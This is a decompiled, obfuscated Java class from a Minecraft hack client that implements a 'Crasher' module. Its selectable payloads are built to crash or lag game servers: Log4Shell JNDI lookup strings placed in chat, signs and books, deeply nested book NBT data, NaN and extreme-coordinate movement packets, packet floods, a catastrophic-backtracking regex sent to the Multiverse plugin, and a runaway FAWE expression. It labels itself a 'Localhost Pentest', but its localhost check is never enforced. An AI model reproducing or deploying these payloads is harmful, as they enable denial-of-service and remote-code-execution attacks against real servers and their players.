package hackclient.rise;

import io.netty.buffer.Unpooled;
import java.util.Locale;
import java.util.Random;
import net.minecraft.init.Blocks;
import net.minecraft.init.Items;
import net.minecraft.item.Item;
import net.minecraft.item.ItemStack;
import net.minecraft.nbt.z;
import net.minecraft.network.ak;
import net.minecraft.network.play.client.ab;
import net.minecraft.network.play.client.t;
import net.minecraft.network.play.client.v;
import net.minecraft.network.play.client.x;
import net.minecraft.util.s;

public class Crasher_CustomMode extends aks<CrasherModule> {
   private static final String xl = "${jndi:rmi://localhost:3000}";
   private static final int xm = 700;
   private static final Random xn = new Random();
   private final BooleanModeValue xo = new BooleanModeValue("Payload", this)
      .add(new SubMode("Pex"))
      .add(new SubMode("Multiverse"))
      .add(new SubMode("FAWE"))
      .add(new SubMode("Log4J"))
      .add(new SubMode("Invalid Move"))
      .add(new SubMode("Rotation"))
      .add(new SubMode("Sign"))
      .add(new SubMode("Book"))
      .add(new SubMode("Chunk"))
      .add(new SubMode("NaN"))
      .add(new SubMode("Fly"))
      .add(new SubMode("Click"))
      .add(new SubMode("Block Click"))
      .add(new SubMode("Window"))
      .add(new SubMode("BEdit"))
      .add(new SubMode("Mare"))
      .add(new SubMode("Interact"))
      .add(new SubMode("One Packet"))
      .add(new SubMode("AAC5"))
      .cr("Invalid Move");
   private final NumberValue xp = new NumberValue(
      "Packets", this, 10, 1, 100, 1, () -> !this.xo.xq().getName().equals("Mare") && !this.xo.xq().getName().equals("Interact")
   );
   @EventLink
   public final dk<ej> xq = var1x -> {
      if (!this.gH()) {
      }

      if (aHu.bki.aUE >= 5) {
         label265: {
            label266: {
               label267: {
                  label268: {
                     label269: {
                        label270: {
                           label271: {
                              label272: {
                                 label273: {
                                    label274: {
                                       label275: {
                                          label276: {
                                             label277: {
                                                label282: {
                                                   label283: {
                                                      label284: {
                                                         label285: {
                                                            String var2x = this.xo.xq().getName();
                                                            byte var3 = -1;
                                                            label182:
                                                            switch (var2x.hashCode()) {
                                                               case -1703884784:
                                                                  if (!var2x.equals("Window")) {
                                                                     return;
                                                                  }

                                                                  var3 = 13;
                                                                  break label275;
                                                               case -1031087172:
                                                                  if (!var2x.equals("Multiverse")) {
                                                                     return;
                                                                  }

                                                                  boolean var21 = true;
                                                                  break label277;
                                                               case 70739:
                                                                  if (!var2x.equals("Fly")) {
                                                                     return;
                                                                  }

                                                                  var3 = 10;
                                                                  break label273;
                                                               case 78043:
                                                                  if (!var2x.equals("NaN")) {
                                                                     return;
                                                                  }

                                                                  var3 = 9;
                                                                  break label272;
                                                               case 80131:
                                                                  if (!var2x.equals("Pex")) {
                                                                     return;
                                                                  }

                                                                  boolean var18 = false;
                                                                  break label282;
                                                               case 2001010:
                                                                  if (!var2x.equals("AAC5")) {
                                                                     return;
                                                                  }

                                                                  var3 = 18;
                                                               default:
                                                                  switch (var3) {
                                                                     case 0:
                                                                        break label282;
                                                                     case 1:
                                                                        break label277;
                                                                     case 2:
                                                                        break label265;
                                                                     case 3:
                                                                        break label266;
                                                                     case 4:
                                                                        break label267;
                                                                     case 5:
                                                                        break label268;
                                                                     case 6:
                                                                        break label269;
                                                                     case 7:
                                                                        break label270;
                                                                     case 8:
                                                                        break label271;
                                                                     case 9:
                                                                        break label272;
                                                                     case 10:
                                                                        break label273;
                                                                     case 11:
                                                                        break label274;
                                                                     case 12:
                                                                        break label182;
                                                                     case 13:
                                                                        break label275;
                                                                     case 14:
                                                                        break label285;
                                                                     case 15:
                                                                        break label284;
                                                                     case 16:
                                                                        break label283;
                                                                     case 17:
                                                                        break label276;
                                                                     case 18:
                                                                        ahu.m(new net.minecraft.network.play.client.f(1.7E301, -999.0, 0.0, true));
                                                                        return;
                                                                     default:
                                                                        return;
                                                                  }
                                                               case 2076425:
                                                                  if (!var2x.equals("Book")) {
                                                                     return;
                                                                  }

                                                                  var3 = 7;
                                                                  break label270;
                                                               case 2150601:
                                                                  if (!var2x.equals("FAWE")) {
                                                                     return;
                                                                  }

                                                                  var3 = 2;
                                                                  break label265;
                                                               case 2390759:
                                                                  if (!var2x.equals("Mare")) {
                                                                     return;
                                                                  }

                                                                  var3 = 15;
                                                                  break label284;
                                                               case 2576861:
                                                                  if (!var2x.equals("Sign")) {
                                                                     return;
                                                                  }

                                                                  var3 = 6;
                                                                  break label269;
                                                               case 24343454:
                                                                  if (!var2x.equals("Rotation")) {
                                                                     return;
                                                                  }

                                                                  var3 = 5;
                                                                  break label268;
                                                               case 63107436:
                                                                  if (!var2x.equals("BEdit")) {
                                                                     return;
                                                                  }

                                                                  var3 = 14;
                                                                  break label285;
                                                               case 65090125:
                                                                  if (!var2x.equals("Chunk")) {
                                                                     return;
                                                                  }

                                                                  var3 = 8;
                                                                  break label271;
                                                               case 65197416:
                                                                  if (!var2x.equals("Click")) {
                                                                     return;
                                                                  }

                                                                  var3 = 12;
                                                                  break;
                                                               case 73595066:
                                                                  if (!var2x.equals("Log4J")) {
                                                                     return;
                                                                  }

                                                                  var3 = 3;
                                                                  break label266;
                                                               case 632202394:
                                                                  if (!var2x.equals("Invalid Move")) {
                                                                     return;
                                                                  }

                                                                  var3 = 4;
                                                                  break label267;
                                                               case 635042390:
                                                                  if (!var2x.equals("Interact")) {
                                                                     return;
                                                                  }

                                                                  var3 = 16;
                                                                  break label283;
                                                               case 1047197685:
                                                                  if (!var2x.equals("Block Click")) {
                                                                     return;
                                                                  }

                                                                  var3 = 11;
                                                                  break label274;
                                                               case 1052307394:
                                                                  if (!var2x.equals("One Packet")) {
                                                                     return;
                                                                  }

                                                                  var3 = 17;
                                                                  break label276;
                                                            }

                                                            for (int var25 = 0; var25 < 30; var25++) {
                                                               ahu.m(
                                                                  new net.minecraft.network.play.client.r(0, 0, 0, 1, this.a(Items.cVg, 2, 700, "a"), (short)0)
                                                               );
                                                            }

                                                            return;
                                                         }

                                                         for (int var24 = 0; var24 < 30; var24++) {
                                                            this.h(this.a(Items.cVh, 2, 700, "a"));
                                                         }

                                                         return;
                                                      }

                                                      for (int var23 = 0; var23 < this.xp.xq().intValue(); var23++) {
                                                         ahu.m(
                                                            new net.minecraft.network.play.client.k(
                                                               new net.minecraft.util.b(aHu.bki.gW, aHu.bki.gX, aHu.bki.gY), 2, this.gL(), 0.0F, 0.0F, 0.0F
                                                            )
                                                         );
                                                      }

                                                      return;
                                                   }

                                                   for (int var4 = 0; var4 < this.xp.xq().intValue(); var4++) {
                                                      ahu.m(
                                                         new net.minecraft.network.play.client.i(
                                                            net.minecraft.network.play.client.j.deq,
                                                            new net.minecraft.util.b(this.gM(), this.gM(), this.gM()),
                                                            net.minecraft.util.ao.dzH
                                                         )
                                                      );
                                                   }

                                                   return;
                                                }

                                                if (aHu.bki.aUE % 20 == 0) {
                                                   aHu.bki.sendChatMessage("/pex promote a a");
                                                   aHu.bki.sendChatMessage("/pex promote b b");
                                                }

                                                return;
                                             }

                                             if (aHu.bki.aUE % 20 == 0) {
                                                aHu.bki.sendChatMessage("/mv ^(.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.++)$^");
                                             }

                                             return;
                                          }

                                          this.h(this.a(Items.cVg, 2, 700, "a"));
                                          return;
                                       }

                                       ahu.m(new t(0, this.a(Items.cVg, 2, 700, "a")));
                                       return;
                                    }

                                    ahu.m(new net.minecraft.network.play.client.r(0, 0, 0, 1, new ItemStack(Blocks.cPc), (short)0));
                                    return;
                                 }

                                 this.gJ();
                                 return;
                              }

                              ahu.m(new net.minecraft.network.play.client.h(Double.NaN, Double.NaN, Double.NaN, Float.NaN, Float.NaN, aHu.bki.aO));
                              return;
                           }

                           this.gI();
                           return;
                        }

                        ahu.m(new net.minecraft.network.play.client.r(0, 0, 0, 1, this.gK(), (short)0));
                        return;
                     }

                     ahu.m(
                        new v(
                           net.minecraft.util.b.dxd,
                           new net.minecraft.util.ba[]{
                              new s("${jndi:rmi://localhost:3000}"),
                              new s("${jndi:rmi://localhost:3000}"),
                              new s("${jndi:rmi://localhost:3000}"),
                              new s("${jndi:rmi://localhost:3000}")
                           }
                        )
                     );
                     return;
                  }

                  ahu.m(new net.minecraft.network.play.client.g(9.223372E18F, 9.223372E18F, aHu.bki.aO));
                  return;
               }

               ahu.m(
                  new net.minecraft.network.play.client.h(Double.MAX_VALUE, Double.MAX_VALUE, Double.MAX_VALUE, Float.MAX_VALUE, Float.MAX_VALUE, aHu.bki.aO)
               );
               return;
            }

            aHu.bki.sendChatMessage("/ ${jndi:rmi://localhost:3000}");
            this.xk().setEnabled(false);
            cg.a("Localhost Pentest", "Sent Log4J test payload", 2500);
            return;
         }

         ahu.n(new x("/to for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}"));
      }
   };

   public Crasher_CustomMode(String var1, CrasherModule var2) {
      super(var1, var2);
   }

   @Override
   public void onEnable() {
      if (!this.gH()) {
      }
   }

   private void gG() {
      this.xk().setEnabled(false);
      cg.a("Localhost Pentest", "Blocked: not connected to localhost", 3000);
   }

   private boolean gH() {
      net.minecraft.client.multiplayer.f var1 = aHu.BQ();
      if (var1 != null && var1.bHf != null) {
         String var2 = this.x(var1.bHf);
         return var2 == null ? false : var2.equals("localhost") || var2.startsWith("127.") || var2.equals("::1") || var2.equals("0:0:0:0:0:0:0:1");
      } else {
         return false;
      }
   }

   private String x(String var1) {
      String var2 = var1.trim();
      if (var2.isEmpty()) {
         return null;
      } else {
         if (var2.startsWith("[")) {
            int var3 = var2.indexOf(93);
            if (var3 <= 0) {
               return null;
            }

            var2 = var2.substring(1, var3);
         } else {
            int var6 = var2.indexOf(58);
            int var4 = var2.lastIndexOf(58);
            if (var6 >= 0 && var6 == var4) {
               var2 = var2.substring(0, var6);
            }
         }

         var2 = var2.trim().toLowerCase(Locale.ROOT);
         return var2.isEmpty() ? null : var2;
      }
   }

   private void gI() {
      double var1 = aHu.bki.gW;
      double var3 = aHu.bki.gX;
      double var5 = aHu.bki.gY;

      for (int var7 = 0; var7 < 32000; var7++) {
         ahu.m(new net.minecraft.network.play.client.f(var1++, var3 >= 255.0 ? 255.0 : var3++, var5++, true));
      }
   }

   private void gJ() {
      double var1 = 0.0;

      for (int var3 = 0; var3 < 200; var3++) {
         var1 = (double)(var3 * 9);
         ahu.m(new net.minecraft.network.play.client.f(aHu.bki.gW, aHu.bki.gX + var1, aHu.bki.gY, false));
      }

      for (int var6 = 0; var6 < 10000; var6++) {
         double var4 = (double)(var6 * 9);
         ahu.m(new net.minecraft.network.play.client.f(aHu.bki.gW, aHu.bki.gX + var1, aHu.bki.gY + var4, false));
      }
   }

   private ItemStack gK() {
      net.minecraft.nbt.n var1 = new net.minecraft.nbt.n();
      net.minecraft.nbt.v var2 = new net.minecraft.nbt.v();
      var2.a(new z("${jndi:rmi://localhost:3000}"));
      var1.R("author", "${jndi:rmi://localhost:3000}");
      var1.R("title", "${jndi:rmi://localhost:3000}");
      var1.a("resolved", (byte)1);
      var1.b("pages", var2);
      ItemStack var3 = new ItemStack(Items.cVg);
      var3.u(var1);
      return var3;
   }

   private ItemStack a(Item var1, int var2, int var3, String var4) {
      net.minecraft.nbt.n var5 = new net.minecraft.nbt.n();
      net.minecraft.nbt.v var6 = new net.minecraft.nbt.v();
      String var7 = this.a(var3, var4);

      for (int var8 = 0; var8 < var2; var8++) {
         var6.a(new z(var7));
      }

      var5.R("author", this.r(16));
      var5.R("title", this.r(16));
      var5.a("resolved", (byte)1);
      var5.b("pages", var6);
      ItemStack var9 = new ItemStack(var1);
      var9.u(var5);
      return var9;
   }

   private ItemStack gL() {
      net.minecraft.nbt.n var1 = new net.minecraft.nbt.n();
      net.minecraft.nbt.v var2 = new net.minecraft.nbt.v();
      var2.a(new z(this.a(833, "⾟")));
      var1.b("pages", var2);
      ItemStack var3 = new ItemStack(Items.cVg);
      var3.u(var1);
      return var3;
   }

   private void h(ItemStack var1) {
      ak var2 = new ak(Unpooled.buffer());
      var2.aO(var1);
      ahu.m(new ab("MC|BEdit", var2));
   }

   private String a(int var1, String var2) {
      StringBuilder var3 = new StringBuilder("{");

      for (int var4 = 0; var4 < var1; var4++) {
         var3.append("extra:[{");
      }

      for (int var5 = 0; var5 < var1; var5++) {
         var3.append("text:").append(var2).append("}],");
      }

      return var3.append("text:").append(var2).append("}").toString();
   }

   private String r(int var1) {
      StringBuilder var2 = new StringBuilder(var1);

      for (int var3 = 0; var3 < var1; var3++) {
         var2.append(xn.nextInt(10));
      }

      return var2.toString();
   }

   private double gM() {
      return xn.nextDouble() * 3.0E7;
   }
}
